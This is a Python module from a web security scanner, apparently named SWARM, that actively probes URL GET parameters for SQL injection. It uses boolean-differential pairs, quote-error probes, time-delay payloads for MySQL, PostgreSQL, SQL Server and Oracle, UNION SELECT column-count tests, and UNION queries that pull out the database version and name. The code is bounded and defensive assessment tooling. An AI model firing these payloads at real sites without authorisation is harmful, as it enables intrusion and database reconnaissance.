"""Native, bounded GET SQL injection assessment techniques.

Payload construction and evidence decisions are independent of the crawler.
The caller injects SWARM's scoped HTTP transport for every active request.
"""
from __future__ import annotations

import hashlib
import json
import re
import statistics
from dataclasses import dataclass
from typing import Callable
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

from swarm.engines.scanner.engine import ScannerFinding, ScannerObservation
from swarm.engines.sql.signals import analyze_sql_error_signals

MAX_UNION_COLUMNS = 5
MIN_TIME_DELTA_MS = 1500
_MARKER = "SWARM_UNION_7F3A91"
_SENSITIVE = re.compile(r"(?:pass(?:word)?|secret|token|csrf|session|auth|cookie|api[_-]?key|credential)", re.I)
_DBMS_TIME = {
    "mysql": " AND SLEEP(2)",
    "postgresql": " AND (SELECT 1 FROM pg_sleep(2)) IS NULL",
    "microsoft_sql_server": "; WAITFOR DELAY '0:0:2'--",
    "oracle": " AND 1=DBMS_PIPE.RECEIVE_MESSAGE('SWARM',2)",
}
_DBMS_DATABASE = {
    "mysql": "CONCAT('SWARM_DATABASE:',DATABASE())",
    "postgresql": "'SWARM_DATABASE:'||current_database()",
    "microsoft_sql_server": "'SWARM_DATABASE:'+DB_NAME()",
    "oracle": "'SWARM_DATABASE:'||(SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual)",
    "ibm_db2": "'SWARM_DATABASE:'||CURRENT SERVER",
}
_DBMS_VERSION = {
    "mysql": "CONCAT('SWARM_VERSION:',VERSION())",
    "postgresql": "'SWARM_VERSION:'||version()",
    "microsoft_sql_server": "'SWARM_VERSION:'+@@VERSION",
    "oracle": "'SWARM_VERSION:'||(SELECT banner FROM v$version WHERE ROWNUM=1)",
    "sqlite": "'SWARM_VERSION:'||sqlite_version()",
    "ibm_db2": "'SWARM_VERSION:'||(SELECT SERVICE_LEVEL FROM TABLE (ENV_GET_INST_INFO()) AS T)",
}

@dataclass(frozen=True, slots=True)
class SqlParameterContext:
    name: str
    original_value: str
    context: str

@dataclass(frozen=True, slots=True)
class SqlAssessmentResult:
    findings: tuple[ScannerFinding, ...]
    fingerprint: str
    fingerprint_confidence: str
    techniques_run: tuple[str, ...]
    payload_events: tuple[dict, ...]


def classify_parameter_context(name: str, value: str) -> SqlParameterContext:
    if not isinstance(name, str) or not name or len(name) > 256 or _SENSITIVE.search(name):
        raise ValueError("Invalid or sensitive parameter name.")
    if not isinstance(value, str) or not value or len(value) > 128 or not value.isascii():
        raise ValueError("Unsupported parameter value.")
    if re.fullmatch(r"-?\d+(?:\.\d+)?", value):
        context = "numeric"
    elif value.startswith('"') and value.endswith('"'):
        context = "double_quoted_string"
    elif value.startswith("'") and value.endswith("'"):
        context = "single_quoted_string"
    elif re.fullmatch(r"[A-Za-z0-9][A-Za-z0-9._-]{0,127}", value):
        context = "unquoted_token"
    else:
        context = "other"
    return SqlParameterContext(name, value, context)


def _boolean_pairs(context: SqlParameterContext, dbms: str | None):
    if context.context == "numeric":
        pairs = [("numeric_and", " AND 1=1", " AND 1=2")]
    elif context.context in {"single_quoted_string", "double_quoted_string"}:
        q = "'" if context.context == "single_quoted_string" else '"'
        pairs = [(f"{context.context}_boolean_pair", f"{q} AND {q}1{q}={q}1", f"{q} AND {q}1{q}={q}2")]
    elif context.context == "unquoted_token":
        pairs = [
            ("unquoted_token_boolean_pair", " AND 1=1", " AND 1=2"),
            ("single_quoted_string_boolean_pair", "' AND '1'='1", "' AND '1'='2"),
        ]
    else:
        pairs = [("other_boolean_pair", " AND 1=1", " AND 1=2")]
    # Add a small, DBMS-aware predicate family. Keep the number of probes
    # bounded; these are syntax alternatives, not a blind payload wordlist.
    dialect_predicates = {
        "mysql": ("mysql_integer_predicate", " AND CAST(1 AS SIGNED)=1", " AND CAST(1 AS SIGNED)=2"),
        "postgresql": ("postgres_integer_predicate", " AND CAST(1 AS INTEGER)=1", " AND CAST(1 AS INTEGER)=2"),
        "microsoft_sql_server": ("mssql_integer_predicate", " AND CONVERT(INT,1)=1", " AND CONVERT(INT,1)=2"),
        "oracle": ("oracle_integer_predicate", " AND TO_NUMBER('1')=1", " AND TO_NUMBER('1')=2"),
        "sqlite": ("sqlite_integer_predicate", " AND CAST(1 AS INTEGER)=1", " AND CAST(1 AS INTEGER)=2"),
        "ibm_db2": ("db2_integer_predicate", " AND INTEGER(1)=1", " AND INTEGER(1)=2"),
    }
    if dbms in dialect_predicates:
        pairs.append(dialect_predicates[dbms])
    if dbms == "mysql":
        pairs.append(("mysql_hash_comment", " AND 1=1 #", " AND 1=2 #"))
    elif dbms in {"postgresql", "oracle", "sqlite", "ibm_db2"}:
        pairs.append(("ansi_line_comment", " AND 1=1-- ", " AND 1=2-- "))
    elif dbms == "microsoft_sql_server":
        pairs.append(("mssql_line_comment", " AND 1=1--", " AND 1=2--"))
    return tuple(pairs)


def _make_url(url: str, parameter: str, replacement: str) -> str:
    parts = urlsplit(url)
    pairs = parse_qsl(parts.query, keep_blank_values=True, max_num_fields=256)
    indices = [i for i, (name, _value) in enumerate(pairs) if name == parameter]
    if not indices:
        raise ValueError("Selected parameter is absent from URL.")
    pairs[indices[0]] = (parameter, replacement)
    return urlunsplit((parts.scheme, parts.netloc, parts.path or "/", urlencode(pairs), ""))


def _digest(observation: ScannerObservation, original: str, tested: str) -> str:
    body = observation.body.decode("utf-8", errors="replace")
    for value in (tested, original):
        if value:
            body = body.replace(value, "<SWARM-INPUT>")
    return hashlib.sha256(body.encode("utf-8")).hexdigest()


def _finding(url: str, parameter: str, title: str, severity: str, confidence: int,
             summary: str, evidence: dict) -> ScannerFinding:
    p = urlsplit(url)
    endpoint = urlunsplit((p.scheme, p.netloc, p.path or "/", "", ""))
    return ScannerFinding("sql_injection", title, severity, confidence, endpoint,
                          parameter, summary, json.dumps(evidence, separators=(",", ":")))


def assess_get_parameter(url: str, parameter: str, baseline: ScannerObservation,
                         request: Callable[[str], ScannerObservation], *,
                         dbms: str | None = None,
                         payload_callback: Callable[[str, str, int, int], None] | None = None
                         ) -> SqlAssessmentResult:
    """Run repeatable boolean/error/timing probes, bounded UNION marker tests,
    and metadata-only version discovery. Never queries application tables.
    """
    pairs = parse_qsl(urlsplit(url).query, keep_blank_values=True, max_num_fields=256)
    selected = next((v for k, v in pairs if k == parameter), None)
    if selected is None:
        raise ValueError("Selected parameter is absent from URL.")
    context = classify_parameter_context(parameter, selected)
    vendor = dbms if dbms in _DBMS_VERSION else None
    findings, events, techniques = [], [], []

    def send(value: str, technique: str, repetition: int) -> ScannerObservation:
        observation = request(_make_url(url, parameter, value))
        events.append({"technique": technique, "parameter": parameter, "payload": value,
                       "repetition": repetition, "status": observation.status_code})
        if payload_callback:
            payload_callback(technique, value, repetition, observation.status_code)
        return observation

    # Boolean differential across the parameter's inferred input context.
    for pair_name, true_suffix, false_suffix in _boolean_pairs(context, vendor):
        true_value, false_value = selected + true_suffix, selected + false_suffix
        true_obs, false_obs = [], []
        for repetition in (1, 2):
            true_obs.append(send(true_value, "boolean", repetition))
            false_obs.append(send(false_value, "boolean", repetition))
        base_hash = _digest(baseline, selected, selected)
        true_hashes = [_digest(x, selected, true_value) for x in true_obs]
        false_hashes = [_digest(x, selected, false_value) for x in false_obs]
        if (all(x.status_code == baseline.status_code for x in (*true_obs, *false_obs))
            and true_hashes[0] == true_hashes[1] == base_hash
            and false_hashes[0] == false_hashes[1] and false_hashes[0] != base_hash):
            findings.append(_finding(url, parameter, f"Boolean SQL injection ({context.context})",
                "high", 90, "Repeated true conditions matched baseline; repeated false conditions produced a stable differential.",
                {"method":"GET","detection":"active_boolean_differential",
                 "technique":f"{context.context}_boolean_pair","context":context.context,
                 "baseline_status":baseline.status_code,
                 "true_statuses":[x.status_code for x in true_obs],
                 "false_statuses":[x.status_code for x in false_obs],
                 "baseline_normalized_sha256":base_hash,"true_normalized_sha256":true_hashes,
                 "false_normalized_sha256":false_hashes,"repeatable":True,"payload_values_stored":False}))
            break
    techniques.append("boolean")

    # Correlate newly introduced, repeatable DBMS error signatures.
    base_signals = analyze_sql_error_signals(baseline.body.decode("utf-8", errors="replace")).signals
    base_keys = {(x.vendor, x.signature) for x in base_signals}
    new_signals = {}
    error_statuses = []
    for suffix in ("'", '"'):
        observations = [send(selected + suffix, "error", n) for n in (1, 2)]
        error_statuses.extend(x.status_code for x in observations)
        signal_sets = [{(x.vendor, x.signature): x for x in
                        analyze_sql_error_signals(o.body.decode("utf-8", errors="replace")).signals}
                       for o in observations]
        for key in signal_sets[0].keys() & signal_sets[1].keys():
            if key not in base_keys:
                new_signals[key] = signal_sets[0][key]
    if new_signals:
        vendors = {x.vendor for x in new_signals.values()}
        if vendor is None and not base_keys and len(vendors) == 1:
            vendor = next(iter(vendors))
        findings.append(_finding(url, parameter, "Possible DBMS-specific error SQLi", "medium", 70,
            "A DBMS error signature appeared repeatedly after quote probes and was absent from baseline.",
            {"method":"GET","detection":"active_error_signal","technique":"repeatable_quote_error_probe",
             "dbms_signals":[{"vendor":x.vendor,"signature":x.signature} for x in new_signals.values()],
             "probe_statuses":error_statuses,"repeatable":True,"payload_values_stored":False}))
    techniques.append("error")

    # Timing checks are only enabled for dialects with a delay primitive.
    if vendor in _DBMS_TIME:
        controls = [request(url).duration_ms for _ in range(2)]
        delayed = [send(selected + _DBMS_TIME[vendor], "time", n) for n in (1, 2)]
        control_median = statistics.median(controls)
        delta = statistics.median(x.duration_ms for x in delayed) - control_median
        stable_controls = max(controls) - min(controls) <= max(500, round(control_median * 0.5))
        repeatable_delay = all(x.duration_ms - control_median >= MIN_TIME_DELTA_MS for x in delayed)
        if (stable_controls and repeatable_delay and delta >= MIN_TIME_DELTA_MS
            and all(x.status_code == baseline.status_code for x in delayed)):
            findings.append(_finding(url, parameter, f"Time-based blind SQLi ({vendor})", "high", 85,
                "Two delay probes exceeded paired baseline latency by the minimum timing threshold.",
                {"method":"GET","detection":"active_time_delay","technique":"time_based_blind",
                 "dbms":vendor,"baseline_durations_ms":controls,
                 "probe_durations_ms":[x.duration_ms for x in delayed],"delta_ms":round(delta),
                 "threshold_ms":MIN_TIME_DELTA_MS,"repeatable":True,"payload_values_stored":False}))
        techniques.append("time")

    # UNION column-count probe uses a unique canary only; no application data is selected.
    union_prefix = selected + (" UNION ALL SELECT " if context.context == "numeric" else '" UNION ALL SELECT ' if context.context == "double_quoted_string" else "' UNION ALL SELECT ")
    union_column_count = None
    marker_absent_from_baseline = _MARKER.encode("ascii") not in baseline.body
    for columns in range(1, 6):
        expr = [f"'{_MARKER}'"] + ["NULL"] * (columns - 1)
        if vendor == "microsoft_sql_server":
            expr[0] = f"CAST('{_MARKER}' AS VARCHAR(64))"
        observed = send(union_prefix + ",".join(expr) + "-- ", "union", columns)
        if marker_absent_from_baseline and _MARKER.encode("ascii") in observed.body:
            confirmation = send(union_prefix + ",".join(expr) + "-- ", "union", columns)
            if _MARKER.encode("ascii") not in confirmation.body:
                continue
            union_column_count = columns
            findings.append(_finding(url, parameter, f"UNION SQL injection ({columns} columns)", "high", 90,
                "A unique canary supplied through a bounded UNION SELECT was reflected in the response.",
                {"method":"GET","detection":"active_union_marker","technique":"union_column_probe",
                 "column_count":columns,"marker_reflected":True,"payload_values_stored":False}))
            break
    techniques.append("union")

    # Version-only metadata expression. No application table names or rows are queried.
    if vendor:
        version_expr = _DBMS_VERSION[vendor]
        observed = send(union_prefix + version_expr + ("," + ",".join(["NULL"] * (union_column_count - 1)) if union_column_count else "") + "-- ", "enumeration", 1)
        match = re.search(r"SWARM_VERSION:([^<\r\n]{1,160})",
                          observed.body.decode("utf-8", errors="replace"), re.I)
        if match:
            banner = " ".join(match.group(1).split())[:160]
            findings.append(_finding(url, parameter, f"DBMS version metadata exposed ({vendor})", "info", 80,
                "A DBMS version expression was evaluated and its banner reflected; no application records were queried.",
                {"method":"GET","detection":"dbms_version_metadata","technique":"version_banner",
                 "dbms":vendor,"version_banner":banner,"payload_values_stored":False}))
        if vendor in _DBMS_DATABASE:
            database_observation = send(union_prefix + _DBMS_DATABASE[vendor] + ("," + ",".join(["NULL"] * (union_column_count - 1)) if union_column_count else "") + "-- ", "enumeration", 2)
            db_match = re.search(r"SWARM_DATABASE:([^<\r\n]{1,128})",
                                 database_observation.body.decode("utf-8", errors="replace"), re.I)
            if db_match:
                database_name = " ".join(db_match.group(1).split())[:128]
                findings.append(_finding(url, parameter, f"Current database metadata exposed ({vendor})", "info", 80,
                    "The DBMS current-database expression was evaluated; no application tables or records were queried.",
                    {"method":"GET","detection":"dbms_database_metadata","technique":"current_database",
                     "dbms":vendor,"database_name":database_name,"payload_values_stored":False}))
    techniques.append("enumeration")
    return SqlAssessmentResult(tuple(findings), vendor or "Not identified",
                               "possible" if vendor else "unknown", tuple(techniques), tuple(events))
